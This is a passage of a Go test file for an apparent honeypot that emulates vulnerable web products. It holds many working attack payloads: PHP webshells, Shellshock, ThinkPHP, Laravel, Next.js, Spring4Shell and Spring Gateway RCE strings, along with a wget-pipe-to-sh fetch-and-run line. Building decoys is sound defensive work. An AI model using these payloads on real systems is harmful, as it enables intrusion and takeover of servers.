package web

import (
	"archive/zip"
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/story"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

const (
	www   = "uid=33(www-data) gid=33(www-data) groups=33(www-data)"
	super = "uid=0(root) gid=0(root) groups=0(root)"
)

func basicAuth(user, pass string) []string {
	return []string{"Authorization", "Basic " + base64.StdEncoding.EncodeToString([]byte(user+":"+pass))}
}

// file is a form with a file in it, and the header for it.
func fileForm(field, name, body string, more ...string) (string, []string) {
	b := "--x\r\nContent-Disposition: form-data; name=\"" + field + "\"; filename=\"" + name + "\"\r\nContent-Type: application/octet-stream\r\n\r\n" + body + "\r\n"
	for i := 0; i+1 < len(more); i += 2 {
		b = "--x\r\nContent-Disposition: form-data; name=\"" + more[i] + "\"\r\n\r\n" + more[i+1] + "\r\n" + b
	}
	return b + "--x--\r\n", []string{"Content-Type", "multipart/form-data; boundary=x"}
}

func (r *reply) cookie(prefix string) []string {
	for _, c := range r.Header.Values("Set-Cookie") {
		if strings.HasPrefix(c, prefix) {
			c, _, _ = strings.Cut(c, ";")
			return []string{"Cookie", c}
		}
	}
	return nil
}

func (b *browser) commands(r *reply) (l []string) {
	for _, e := range r.of(event.Command) {
		l = append(l, e.Command)
	}
	return l
}

// The bug that gave every copy away: a directory nobody has, and a way out of it.
func TestNoWayOut(t *testing.T) {
	for _, b := range []*browser{open(t), with(t, "wordpress"), with(t, "grafana")} {
		for path, code := range map[string]int{
			"/zq9x7/../../../../../../etc/passwd": 400, "/zq9x7/..%2f..%2f..%2f..%2fetc%2fpasswd": 400, "/zq9x7/%252e%252e/%252e%252e/%252e%252e/etc/passwd": 404,
			"/public/plugins/zzz/../../../../../../etc/passwd": 400, "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd": 400, "/file/../../../../../etc/passwd": 400, "/zq9x7/..%255c..%255cetc/passwd": 404,
			"/grafana/public/plugins/alertlist/../../../../../../../../etc/passwd": 400, "/static/..%c0%af..%c0%af..%c0%afetc/passwd": 404, "/cgi-bin/zq?file=../../../../etc/passwd": 404,
		} {
			r := b.get(path)
			if r.StatusCode != code || strings.Contains(r.body, "root:x:0:0") || !r.tagged("traversal") || !strings.Contains(r.body, "nginx/1.24.0 (Ubuntu)") {
				t.Errorf("port %d %s: %d, tagged %v: %.120q", b.port, path, r.StatusCode, r.tagged("traversal"), r.body)
			}
		}
		for _, path := range []string{"/?lang=../../../../etc/passwd", "/index.php?lang=../../../../etc/passwd", "/index.php?option=com_zq9x7&view=../../../../../etc/passwd%00"} {
			if r := b.get(path); strings.Contains(r.body, "root:x:0:0") {
				t.Errorf("port %d %s hands out a file", b.port, path)
			}
		}
		b.check(b.do("POST", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "echo; id"), 400)
		if r := b.get("/cgi-bin/zq", "User-Agent", "() { :; }; echo; /usr/bin/id"); r.StatusCode != http.StatusNotFound || !r.tagged("shellshock") {
			t.Errorf("shellshock: %d", r.StatusCode)
		}
	}
}

// Asked for as a scanner does, no install is more than a few products, and one that is not there is nginx's 404 with the
// attempt on record.
func TestFewProducts(t *testing.T) {
	pages := map[string]string{"/wp-login.php": "wordpress", "/_ignition/health-check": "laravel", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php": "phpunit", "/@vite/client": "vite", "/actuator/env": "spring", "/nacos/": "nacos",
		"/druid/login.html": "druid", "/solr/": "solr", "/geoserver/web/": "geoserver", "/manager/html": "tomcat", "/console/login/LoginForm.jsp": "weblogic", "/jenkins/login": "jenkins", "/remote/login": "fortigate", "/owa/auth/logon.aspx": "owa",
		"/server-status": "apache-status", "/grafana/login": "grafana", "/HNAP1/": "hnap", "/currentsetting.htm": "netgear", "/device.rsp": "tbk", "/board.cgi": "vacron", "/shell": "jaws", "/cgi-bin/nas_sharing.cgi": "dlink-nas", "/cgi-bin/luci/": "luci", "/boaform/admin/formLogin": "boa", "/GponForm/diag_Form": "gpon"}
	missing := 0
	for i := range 6 {
		m := machine(fmt.Sprint("few ", i), false)
		for _, port := range []uint16{80, 8080, 8443} {
			b, n := openAs(t, m, port), 0
			for path, product := range pages {
				r := b.get(path)
				if there := r.StatusCode != http.StatusNotFound; there != m.Story.HasOn(product, port) {
					t.Errorf("install %d port %d %s: %d", i, port, path, r.StatusCode)
				} else if there {
					n++
				} else {
					missing++
				}
				if len(r.of(event.HTTPRequest)) != 1 {
					t.Errorf("%s was not recorded", path)
				}
			}
			if n > 2 {
				t.Errorf("install %d is %d products on port %d", i, n, port)
			}
		}
	}
	if missing < 300 {
		t.Errorf("only %d of the pages were missing", missing)
	}
	b := with(t, "grafana")
	if r := b.do("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php system('id');"); r.StatusCode != http.StatusNotFound || !r.tagged("php-injection") || len(r.of(event.Command)) != 0 {
		t.Errorf("a hole that is not here: %d %+v", r.StatusCode, r.log)
	}
	if r := b.get("/actuator/gateway/routes"); r.body != "" && r.StatusCode != http.StatusNotFound {
		t.Errorf("no spring here: %d", r.StatusCode)
	}
}

// Two installs do not look alike, neither in their own pages nor in what lies about.
func TestInstallsDiffer(t *testing.T) {
	a, b := openAs(t, machine("one", false), 80), openAs(t, machine("two", false), 80)
	p, q := newSite(a.d, false), newSite(b.d, false)
	if slices.Equal(sorted(p.files), sorted(q.files)) || fmt.Sprint(p.own) == fmt.Sprint(q.own) || p.own.Title == q.own.Title {
		t.Error("the same files or pages on both")
	}
}

// Every page a bot may ask for renders, says it is nginx, loads nothing from elsewhere and gives no error away.
func TestEveryPage(t *testing.T) {
	b := open(t)
	s := newSite(b.d, false)
	paths := sorted(s.files)
	for _, p := range s.products {
		paths = append(append(paths, sorted(p.exact)...), sorted(p.under)...)
	}
	var cookies []string
	for _, n := range []string{"session", "phpMyAdmin", "JSESSIONID", "ADMINCONSOLESESSION", "cadata", "SVPNCOOKIE", "sysauth_http", "grafana_session", "JSESSIONID." + b.d.Machine.Seed.Hex("jenkins/cookie", 8)} {
		cookies = append(cookies, n+"="+s.seal(n, 32))
	}
	cookies = append(cookies, s.wpCookie()+"="+s.wpSession("admin"))
	paths = append(paths, "/wp-admin/plugins.php", "/wp-admin/theme-editor.php", "/wp-admin/user-new.php", "/wp-admin/users.php", "/server-status?auto", "/api/v1/nodes", "/api/v1/gpus", "/api/v1/jobs", "/api/v1/users", "/api/v1/keys", "/api/v1/version", "/manager/text/list", "/manager/html", "/?author=1", "/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=99")
	for _, p := range paths {
		for _, h := range [][]string{nil, append([]string{"Cookie", strings.Join(cookies, "; ")}, basicAuth("admin", "b")...)} {
			r := b.get(p, h...)
			if r.StatusCode >= 500 {
				t.Errorf("%s: %.300s", p, r.raw)
			}
			if r.Header.Get("Server") != serverName {
				t.Errorf("%s: server %q", p, r.Header.Get("Server"))
			}
			for _, bad := range []string{"%!", "<no value>", "ZgotmplZ", `src="http`, "{{", "honeypot"} {
				if strings.Contains(strings.ReplaceAll(r.body, `src="http://`+b.host+"/", ""), bad) && (bad != "{{" || p != "/solr/") && !strings.Contains(r.Header.Get("Content-Type"), "octet") {
					t.Errorf("%s contains %q", p, bad)
				}
			}
			if strings.Contains(r.Header.Get("Content-Type"), "json") && !json.Valid([]byte(r.body)) && r.body != "" {
				t.Errorf("%s is not JSON: %.200s", p, r.body)
			}
		}
	}
}

func TestSignIn(t *testing.T) {
	m := machine("sign in", false)
	for i := 0; m.Story.HasOn("wordpress", 80); i++ {
		m = machine(fmt.Sprint("sign in ", i), false)
	}
	b := openAs(t, m, 80)
	o := newSite(b.d, false).own
	b.check(b.get("/login"), 200, "password")
	away := 302
	if m.Story.HasOn("nextjs", 80) { // whose middleware keeps the method
		away = 307
	}
	for _, c := range []string{o.Cookie + "=1", o.Cookie + "=" + strings.Repeat("a", 48), o.Cookie + "="} {
		b.check(b.get(o.Dash[0], "Cookie", c), away, "Location: /login")
	}
	r := b.check(b.do("POST", "/login", "username=admin&password=hunter2"), 302, "Location: "+o.Dash[0])
	if l := r.of(event.Login); len(l) != 1 || l[0].User != "admin" || l[0].Password != "hunter2" || l[0].Data["accepted"] != true {
		t.Errorf("login recorded as %+v", l)
	}
	if l := b.check(b.do("POST", "/login", "username=admin&password=other"), 200, newSite(b.d, false).skin.say(wrongOnPage)).of(event.Login); len(l) != 1 || l[0].Data["accepted"] != false {
		t.Errorf("a second password: %+v", l)
	}
	cookie := r.cookie(o.Cookie + "=")
	b.check(b.get(o.Dash[0], cookie...), 200, m.GPUs[0].UUID, m.PrivateIP.String(), "RUNNING")
	b.check(b.do("POST", o.Ping[0], "host="+url.QueryEscape("127.0.0.1; id"), cookie...), 200, www)
	b.check(b.do("POST", o.Ping[0], "host="+url.QueryEscape(";echo pwned > /tmp/mark"), cookie...), 200)
	b.check(b.do("POST", o.Ping[0], "host="+url.QueryEscape(";cat /tmp/mark"), cookie...), 200, "pwned") // files stay
	b.check(b.do("POST", o.Ping[0], "host=;id"), away)
	b.check(b.get(o.Fetch[0]+"?url=http://169.254.169.254/latest/meta-data/", cookie...), 502) // it is in a rack, not in a cloud
	b.check(b.get(o.Fetch[0]+"?url=http://203.0.113.80/", cookie...), 502)

	api := b.check(b.do("POST", o.API+"login", `{"username":"root","password":"é\"x"}`, "Content-Type", "application/json"), 200, `"token"`)
	if l := api.of(event.Login); len(l) != 1 || l[0].Password != `é"x` {
		t.Errorf("JSON login recorded as %+v", l)
	}
	var got struct{ Token string }
	_ = json.Unmarshal([]byte(api.body), &got)
	b.check(b.do("POST", o.API+"login", `{"username":"root","password":"b"}`, "Content-Type", "application/json"), 401)
	key := secretsOf(m).gateway
	b.check(b.get(o.API+o.Keys), 401, newSite(b.d, false).skin.say(noKey))
	if r := b.check(b.get(o.API+o.Keys, "Authorization", "Bearer x"), 401); len(r.of(event.Login)) != 1 {
		t.Error("a key that is wrong was not recorded")
	}
	b.check(b.get(o.API+o.Keys, "Authorization", "Bearer "+got.Token), 200, key)
	b.check(b.do("POST", o.API+o.Jobs, `{"command":"id"}`, "Authorization", "Bearer "+key, "Content-Type", "application/json"), 200, www)

	// One page hands out files, by one name, and every other name is nothing.
	b.check(b.get(o.Read[0]+"?"+o.Field+"=../../../../../etc/passwd"), 200, "root:x:0:0:root:/root:/bin/bash")
	b.check(b.get(o.Read[0]+"?zq=/etc/passwd"), 400, o.Field)
	b.check(b.get(o.Read[0]+"?"+o.Field+"=/etc/shadow"), 404)
	r = b.check(b.get(o.Read[0]+"?"+o.Field+"="+url.QueryEscape("php://filter/convert.base64-encode/resource=/etc/hostname")), 200)
	if h, _ := base64.StdEncoding.DecodeString(r.body); strings.TrimSpace(string(h)) != m.Hostname {
		t.Errorf("host name %q", h)
	}
}

// Each program reads the fields of its own form, lets the first password in, and says no to the next as it does.
func TestLogins(t *testing.T) {
	for _, c := range []struct {
		product, path, body string
		user                string
		code                int
		text                string
		refused             int
		no                  string
	}{
		{"phpmyadmin", "", "pma_username=root&pma_password=%s", "root", 302, "index.php?route=/", 200, "Access denied for user"},
		{"tomcat", "/manager/html", "", "tomcat", 200, "Tomcat Web Application Manager", 401, "conf/tomcat-users.xml"},
		{"jenkins", "/jenkins/j_spring_security_check", "j_username=admin&j_password=%s", "admin", 302, "Location: /jenkins/\r\n", 302, "/jenkins/loginError"},
		{"grafana", "/grafana/login", `{"user":"admin","password":"%s"}`, "admin", 200, "Logged in", 401, "invalid username or password"},
		{"nacos", "/nacos/v1/auth/login", "username=nacos&password=%s", "nacos", 200, "accessToken", 403, "unknown user!"},
		{"druid", "/druid/submitLogin", "loginUsername=admin&loginPassword=%s", "admin", 200, "success", 200, "error"},
		{"weblogic", "/console/j_security_check", "j_username=weblogic&j_password=%s", "weblogic", 302, "console.portal", 200, "Authentication Denied"},
		{"geoserver", "/geoserver/j_spring_security_check", "username=admin&password=%s", "admin", 302, "/geoserver/web/\r\n", 302, "error=true"},
		{"owa", "/owa/auth.owa", "username=administrator&password=%s", "administrator", 302, "/owa/\r\n", 302, "reason=2"},
		{"owa", "/autodiscover/autodiscover.xml", "", "administrator", 200, "Autodiscover", 401, "Negotiate"},
		{"fortigate", "/remote/logincheck", "ajax=1&username=admin&credential=%s", "admin", 200, "ret=1,redir=/sslvpn/portal.html", 200, "sslvpn_login_permission_denied"},
		{"boa", "/boaform/admin/formLogin", "username=admin&psd=%s", "admin", 302, "Location: /\r\n", 200, "bad password"},
		{"luci", "/cgi-bin/luci/", "luci_username=root&luci_password=%s", "root", 302, "sysauth_http", 403, "Invalid username and/or password"},
	} {
		b := with(t, c.product)
		if c.path == "" {
			for _, p := range newSite(b.d, false).products {
				if p.name == c.product {
					c.path = sorted(p.under)[0] + "index.php"
				}
			}
		}
		for i, pass := range []string{"pass-1", "pass-2", "pass-1"} {
			method, body, h := "POST", c.body, []string(nil)
			if body == "" {
				method, h = "GET", basicAuth(c.user, pass)
			} else {
				body = fmt.Sprintf(body, pass)
			}
			r := b.do(method, c.path, body, h...)
			code, text := c.code, c.text
			if i == 1 {
				code, text = c.refused, c.no
			}
			if l := r.of(event.Login); r.StatusCode != code || !strings.Contains(r.raw, text) || len(l) != 1 || l[0].User != c.user || l[0].Password != pass || l[0].Data["accepted"] != (i != 1) {
				t.Errorf("%s, %s: logins %+v, reply %.500q", c.path, pass, l, r.raw)
			}
		}
	}
	b := with(t, "wordpress")
	ping := b.do("POST", "/xmlrpc.php", "<methodCall><methodName>pingback.ping</methodName><params><param><value><string>http://203.0.113.9/</string></value></param><param><value>http://gpu.example.test/</value></param></params></methodCall>")
	if f := ping.of(event.Forward); len(f) != 1 || f[0].Data["target"] != "http://203.0.113.9/" {
		t.Errorf("pingback: %+v", f)
	}
}

// Shells of the kinds that are really sent, through the page for uploads.
func TestShells(t *testing.T) {
	b := open(t)
	o := newSite(b.d, false).own
	in := b.do("POST", "/login", "username=admin&password=a").cookie("session=")
	put := func(name, src string) string {
		t.Helper()
		body, h := fileForm("file", name, src)
		r := b.check(b.do("POST", o.Upload[0], body, append(h, in...)...), 200, o.Files+"/")
		if u := r.of(event.FileUpload); len(u) != 1 || u[0].Size != int64(len(src)) || u[0].SHA256 == "" {
			t.Errorf("upload recorded as %+v", u)
		}
		return o.Files + "/" + name
	}
	b.check(b.get(put("s.php", `<?php if(isset($_REQUEST['c'])){ echo "<pre>"; system($_REQUEST['c']); echo "</pre>"; } ?>`)+"?c=whoami"), 200, "<pre>www-data\n</pre>")
	b.check(b.get(put("tick.php", "<?=`$_GET[0]`?>")+"?0=id"), 200, www)
	b.check(b.get(put("exec.php", `<?php exec($_GET['c'],$o); echo implode("\n",$o);`)+"?c=id"), 200, www)
	b.check(b.get(put("proc.php", `<?php $p=proc_open($_GET['c'],[1=>['pipe','w']],$q); echo stream_get_contents($q[1]);`)+"?c=id"), 200, www)
	ant := put("ant.php", `<?php @eval($_POST['ant']);?>`)
	body := `@ini_set("display_errors","0");@set_time_limit(0);function asenc($out){return $out;};function asoutput(){$output=ob_get_contents();ob_end_clean();echo "4a1f"."9c2";echo @asenc($output);echo "77b"."e01";}ob_start();try{$D=dirname($_SERVER["SCRIPT_FILENAME"]);$R="{$D}	";$u=(function_exists("posix_getegid"))?@posix_getpwuid(@posix_geteuid()):"";$s=($u)?$u["name"]:@get_current_user();$R.=php_uname()."	{$s}";echo $R;;}catch(Exception $e){echo "ERROR://".$e->getMessage();};asoutput();die();`
	b.check(b.do("POST", ant, "ant="+url.QueryEscape(body)), 200, "4a1f9c2"+root+o.Files, "\twww-data77be01", b.d.Machine.Hostname)

	// What a shell writes is there afterwards, and kept.
	r := b.check(b.get(put("w.php", `<?php file_put_contents('x9.php', '<?php system($_GET[1]);'); echo 'ok';`)), 200, "ok")
	if u := r.of(event.FileUpload); len(u) != 1 || u[0].SHA256 == "" {
		t.Errorf("the second stage was not kept: %+v", u)
	}
	b.check(b.get(o.Files+"/x9.php?1=id"), 200, www)
	up := put("up.php", `<form method=post enctype=multipart/form-data><input type=file name=f></form><?php if($_FILES){echo move_uploaded_file($_FILES['f']['tmp_name'],$_FILES['f']['name'])?'done':'no';}`)
	form, h := fileForm("f", "deep.php", "<?php echo 6*7;")
	b.check(b.do("POST", up, form, h...), 200, "done")
	if r := b.check(b.get(o.Files+"/deep.php"), 200); r.body != "42" {
		t.Errorf("deep.php: %q", r.body)
	}

	put("notes.txt", "hello")
	b.check(b.get(o.Files+"/notes.txt"), 200, "hello")
	// A name cannot leave the directory, and an upload to a page that is not there is kept too.
	form, h = fileForm("file", "../../../../etc/cron.d/x", "bad")
	b.check(b.do("POST", o.Upload[0], form, append(h, in...)...), 200, o.Files+"/x")
	form, h = fileForm("file", "e.php", "<?php")
	if r := b.check(b.do("POST", "/no/such/uploader.php", form, h...), 404); len(r.of(event.FileUpload)) != 1 {
		t.Error("the file was not kept")
	}
	if r := b.check(b.do("PUT", "/shell.aspx", "<%= 1 %>"), 405); len(r.of(event.FileUpload)) != 1 {
		t.Error("the file put was not kept")
	}
	// A large one is whole in the quarantine and can be unpacked.
	big, h := fileForm("file", "big.bin", strings.Repeat("0123456789abcdef", 5<<16))
	if r := b.check(b.do("POST", o.Upload[0], big, append(h, in...)...), 200); r.of(event.FileUpload)[0].Size != 5<<20 {
		t.Error("the large file was cut")
	}
}

func zipOf(files ...string) string {
	var b bytes.Buffer
	z := zip.NewWriter(&b)
	for i := 0; i+1 < len(files); i += 2 {
		w, _ := z.Create(files[i])
		_, _ = w.Write([]byte(files[i+1]))
	}
	_ = z.Close()
	return b.String()
}

func TestPHPProducts(t *testing.T) {
	b := with(t, "phpunit")
	const at = "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
	b.check(b.do("POST", at, "<?php system('id'); ?>"), 200, www)
	b.check(b.do("POST", at, "<?php echo(md5('hello')); ?>"), 200, "5d41402abc4b2a76b9719d911017c592")
	b.check(b.do("POST", "/lib"+at, "<?php echo 1;"), 404)

	b = with(t, "phpcgi")
	for _, p := range []string{"/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "/index.php?-d+allow_url_include%3dOn+-d+auto_prepend_file%3dphp%3a%2f%2finput"} {
		b.check(b.do("POST", p, "<?php echo shell_exec(base64_decode('aWQ=')); die(); ?>"), 200, www)
	}

	b = with(t, "thinkphp")
	for _, p := range []string{`/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id`, `/?s=index/think\Container/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id`, `/index.php?s=index/\think\Request/input&filter=system&data=id`} {
		b.check(b.get(p), 200, www)
	}
	b.check(b.do("POST", "/index.php?s=captcha", "_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]=id"), 200, www)
	b.check(b.do("POST", "/index.php?s=index/index/index", "s=id&_method=__construct&method=&filter[]=system"), 200, www)
	b.check(b.get(`/index.php?s=index/\think\template\driver\file/write&cacheFile=zq.php&content=`+url.QueryEscape("<?php echo 40+2;")), 200)
	b.check(b.get("/zq.php"), 200, "42")

	b = with(t, "phpmyadmin")
	var pma string
	for p := range newSite(b.d, false).products[3].under {
		pma = p
	}
	in := b.do("POST", pma+"index.php", "pma_username=root&pma_password=root").cookie("phpMyAdmin=")
	b.check(b.do("POST", pma+"index.php?route=/sql", "sql_query="+url.QueryEscape(`SELECT "<?php system($_GET['c']); ?>" INTO OUTFILE '/var/www/html/q1.php'`), in...), 200)
	b.check(b.get("/q1.php?c=id"), 200, www)
	b.do("POST", pma+"index.php?route=/sql", "sql_query="+url.QueryEscape(`SET GLOBAL general_log_file='/var/www/html/q2.php'`), in...)
	b.do("POST", pma+"index.php?route=/sql", "sql_query="+url.QueryEscape(`SELECT '<?php system("id"); ?>'`), in...)
	b.check(b.get("/q2.php"), 200, "mysqld, Version", www)
}

func TestWordPress(t *testing.T) {
	b := with(t, "wordpress")
	b.check(b.get("/"), 200, `content="WordPress `+wpVersion(b.d.Machine)+`"`, b.d.Machine.Story.Title("blog")[:3])
	b.check(b.get("/wp-json/wp/v2/users"), 200, secretsOf(b.d.Machine).admin)
	b.check(b.get("/wp-admin/", "Cookie", "wordpress_logged_in_x=1"), 302, "wp-login.php?redirect_to=")
	in, _ := b.wpGuess("admin")
	b.check(b.get("/wp-admin/", in...), 200, "WordPress "+wpVersion(b.d.Machine)+" running ")
	form, h := fileForm("pluginzip", "zq.zip", zipOf("zq/zq.php", "<?php /* Plugin Name: zq */ file_put_contents(__DIR__.'/on.txt','x');", "zq/sh.php", "<?php system($_GET['c']);"))
	r := b.check(b.do("POST", "/wp-admin/update.php?action=upload-plugin", form, append(h, in...)...), 200, "Plugin installed successfully.", "plugin=zq")
	if len(r.of(event.FileUpload)) != 1 {
		t.Error("the plugin was not kept")
	}
	b.check(b.get("/wp-content/plugins/zq/sh.php?c=id"), 200, www)
	b.check(b.get("/wp-admin/plugins.php?action=activate&plugin="+url.QueryEscape("zq/zq.php"), in...), 302, "activate=true")
	b.check(b.get("/wp-content/plugins/zq/on.txt"), 200)
	b.check(b.do("POST", "/wp-admin/admin-ajax.php", "action=edit-theme-plugin-file&theme=twentytwentyfive&file=404.php&newcontent="+url.QueryEscape("<?php system('id');"), in...), 200, `"success":true`)
	b.check(b.get("/wp-content/themes/twentytwentyfive/404.php"), 200, www)
}

// phar in a log, as the public exploit for CVE-2021-3129 puts it there.
func TestLaravel(t *testing.T) {
	b := with(t, "laravel")
	k := secretsOf(b.d.Machine)
	chain := `O:32:"Monolog\Handler\SyslogUdpHandler":1:{s:6:"socket";O:29:"Monolog\Handler\BufferHandler":7:{s:7:"handler";N;s:10:"bufferSize";i:-1;s:6:"buffer";a:1:{i:0;a:2:{i:0;s:2:"id";s:5:"level";N;}}s:5:"level";N;s:11:"initialized";b:1;s:11:"bufferLimit";i:-1;s:10:"processors";a:2:{i:0;s:7:"current";i:1;s:6:"system";}}}`
	solve := func(file string) *reply {
		return b.do("POST", "/_ignition/execute-solution", toJSON(map[string]any{"solution": larval + "MakeViewVariableOptionalSolution", "parameters": map[string]string{"variableName": "username", "viewFile": file}}), "Content-Type", "application/json")
	}
	b.check(b.get("/_ignition/health-check"), 200, "can_execute_commands")
	b.check(solve("php://filter/write=convert.iconv.utf-8.utf-16be|convert.quoted-printable-encode|convert.iconv.utf-16be.utf-8|convert.base64-decode/resource=../storage/logs/laravel.log"), 200)
	b.check(solve("AA"), 500, "failed to open stream")
	var qp strings.Builder
	for _, c := range base64.StdEncoding.EncodeToString([]byte("GIF89a<?php __HALT_COMPILER(); ?>\r\n" + chain)) {
		fmt.Fprintf(&qp, "=%02X=00", c)
	}
	b.check(solve(qp.String()+"a"), 500)
	b.check(solve("php://filter/write=convert.quoted-printable-decode|convert.iconv.utf-16le.utf-8|convert.base64-decode/resource=../storage/logs/laravel.log"), 200)
	b.check(solve("phar:///var/www/html/storage/logs/laravel.log/test.txt"), 500, www, `"test.txt\" is not a file in phar`, "Illuminate")

	// CVE-2018-15133, with the key that lies about in .env.
	b.check(b.get("/.env"), 200, "APP_KEY="+k.appKey)
	key, _ := base64.StdEncoding.DecodeString(strings.TrimPrefix(k.appKey, "base64:"))
	c, err := aes.NewCipher(key)
	if err != nil {
		t.Fatal(err)
	}
	iv, text := make([]byte, 16), []byte(chain)
	n := 16 - len(text)%16
	text = append(text, bytes.Repeat([]byte{byte(n)}, n)...)
	cipher.NewCBCEncrypter(c, iv).CryptBlocks(text, text)
	sealed, _ := json.Marshal(map[string]string{"iv": base64.StdEncoding.EncodeToString(iv), "value": base64.StdEncoding.EncodeToString(text), "mac": "x"})
	b.check(b.do("POST", "/", "a=1", "X-XSRF-TOKEN", base64.StdEncoding.EncodeToString(sealed)), 200, www)
}

func TestReact2Shell(t *testing.T) {
	b := with(t, "nextjs")
	b.check(b.get("/login"), 200, "X-Powered-By: Next.js", "/_next/static/chunks/")
	for _, s := range newSite(b.d, false).chunks() {
		b.check(b.get(s), 200, "webpackChunk_N_E")
	}
	send := func(js string) *reply {
		p, _ := json.Marshal(js)
		return b.do("POST", "/", "--x\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"_response\":{\"_prefix\":"+string(p)+",\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}\r\n--x\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n--x--\r\n", "Next-Action", "x", "Content-Type", "multipart/form-data; boundary=x")
	}
	const cp = "process.mainModule.require('child_process')."
	b.check(send("var res="+cp+"execSync('id').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${encodeURIComponent(res)};307;`});"), 303, "x-action-redirect: /login?a=uid%3D33(www-data)")
	for _, js := range []string{cp + "execSync('id')", cp + "spawnSync('sh',['-c','id']).stdout", cp + "execSync(Buffer.from('aWQ=','base64').toString())"} {
		r := b.check(send("var res="+js+".toString().trim();throw Object.assign(new Error('x'),{digest:`${res}`});"), 500, `1:E{"digest":"`+www+`"}`)
		if r.Header.Get("X-Action-Redirect") != "" {
			t.Error("a redirect nobody asked for")
		}
	}
	if r := send(cp + "exec('wget -qO- http://127.0.0.1:9/r2|sh')"); r.StatusCode != http.StatusInternalServerError || !slices.Contains(b.commands(r), "wget -qO- http://127.0.0.1:9/r2|sh") {
		t.Errorf("exec: %d %v", r.StatusCode, b.commands(r))
	}
	at := time.Now()
	send(cp + "exec('sleep 9')")
	if d := time.Since(at); d > raced.Limit(3*time.Second) {
		t.Errorf("exec waits for its command: %v", d)
	}
	odd := "new WebAssembly.Module(zq(1,,2))"
	if r := send(odd); !slices.Contains(b.commands(r), odd) {
		t.Errorf("a script that cannot be read is lost: %v", b.commands(r))
	}
	b.check(b.do("POST", "/", "[]", "Next-Action", "x", "Content-Type", "text/plain"), 404, "Server action not found.")
}

func TestVite(t *testing.T) {
	b := with(t, "vite")
	b.check(b.get("/@vite/client"), 200, "vite")
	b.check(b.get("/@fs/etc/passwd"), 403, "403 Restricted", "outside of Vite serving allow list")
	for _, q := range []string{"?raw??", "?import&raw??"} {
		b.check(b.get("/@fs/etc/passwd"+q), 200, `export default "root:x:0:0:root:/root:/bin/bash\n`, "text/javascript")
	}
	b.check(b.get("/@fs/etc/shadow?raw??"), 404)
	// The path of a file works by itself too, but only as a module.
	b.check(b.get("/etc/passwd"), 404)
	b.check(b.get("/etc/passwd?raw"), 403, "403 Restricted")
	b.check(b.get("/etc/passwd?raw??"), 200, "root:x:0:0")
	b.check(b.get("/etc/passwd?.svg?.wasm?init"), 200, "import initWasm", "sourceMappingURL=")
	b.check(b.get("/no/such/file?raw??"), 404, "nginx")

	// The name of a module that is not there is in the module, and what follows a quote in it is program.
	b.check(b.get("/@vite/client"), 200, "vite:ws:connect")
	b.check(b.get("/@id/__vite-browser-external:zq9%60"), 200, "text/javascript", "throw new Error(`Module \"zq9`", "module-externalized-for-browser-compatibility")
	b.check(b.get("/@fs/etc/passwd"), 403)
	b.check(b.get("/@id/__vite-browser-external:x%60);import%20%22/etc/passwd%22;//"), 200)
	b.check(b.get("/@fs/etc/passwd"), 200, "root:x:0:0")
	b.check(b.get("/@fs/etc/group"), 403)
	r := b.get("/@id/__vite-browser-external:x%60);new%20Worker(new%20URL('x',import.meta.url),%7Btype:process.mainModule.require('child_process').execSync('id%3Epublic/zq.txt')%7D);//")
	if l := r.of(event.Command); len(l) != 1 || l[0].Command != "id>public/zq.txt" || !slices.Contains(l[0].Tags, "CVE-2026-140097") {
		t.Errorf("ran %+v", l)
	}
}

func TestJavaProducts(t *testing.T) {
	b := with(t, "spring")
	const route = `{"id":"zq","filters":[{"name":"AddResponseHeader","args":{"name":"Result","value":"#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}"}}],"uri":"http://example.com"}`
	j := []string{"Content-Type", "application/json"}
	b.check(b.do("POST", "/actuator/gateway/routes/zq", route, j...), 201)
	b.check(b.do("POST", "/actuator/gateway/refresh", "", j...), 200)
	b.check(b.get("/actuator/gateway/routes/zq"), 200, www)
	b.check(b.do("DELETE", "/actuator/gateway/routes/zq", ""), 200)
	b.check(b.get("/actuator/gateway/routes/zq"), 404)
	drop := "class.module.classLoader.resources.context.parent.pipeline.first."
	b.do("POST", "/", drop+"pattern="+url.QueryEscape(`%{c2}i if("j".equals(request.getParameter("pwd"))){ java.io.InputStream in = %{c1}i.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } } %{suffix}i`)+"&"+drop+"suffix=.jsp&"+drop+"directory=webapps/ROOT&"+drop+"prefix=tomcatwar&"+drop+"fileDateFormat=", "suffix", "%>//", "c1", "Runtime", "c2", "<%")
	b.check(b.get("/tomcatwar.jsp?pwd=j&cmd=id"), 200, www)

	b = with(t, "nacos")
	b.check(b.do("POST", "/nacos/v1/auth/users", "username=zq&password=zq1", "User-Agent", "Nacos-Server"), 200, "create user ok!")
	b.check(b.get("/nacos/v1/auth/users?pageNo=1&pageSize=9"), 200, `"username":"zq"`)
	b.check(b.do("POST", "/nacos/v1/auth/users/login", "username=zq&password=other"), 403)
	b.check(b.do("POST", "/nacos/v1/auth/users/login", "username=zq&password=zq1"), 200, "accessToken")
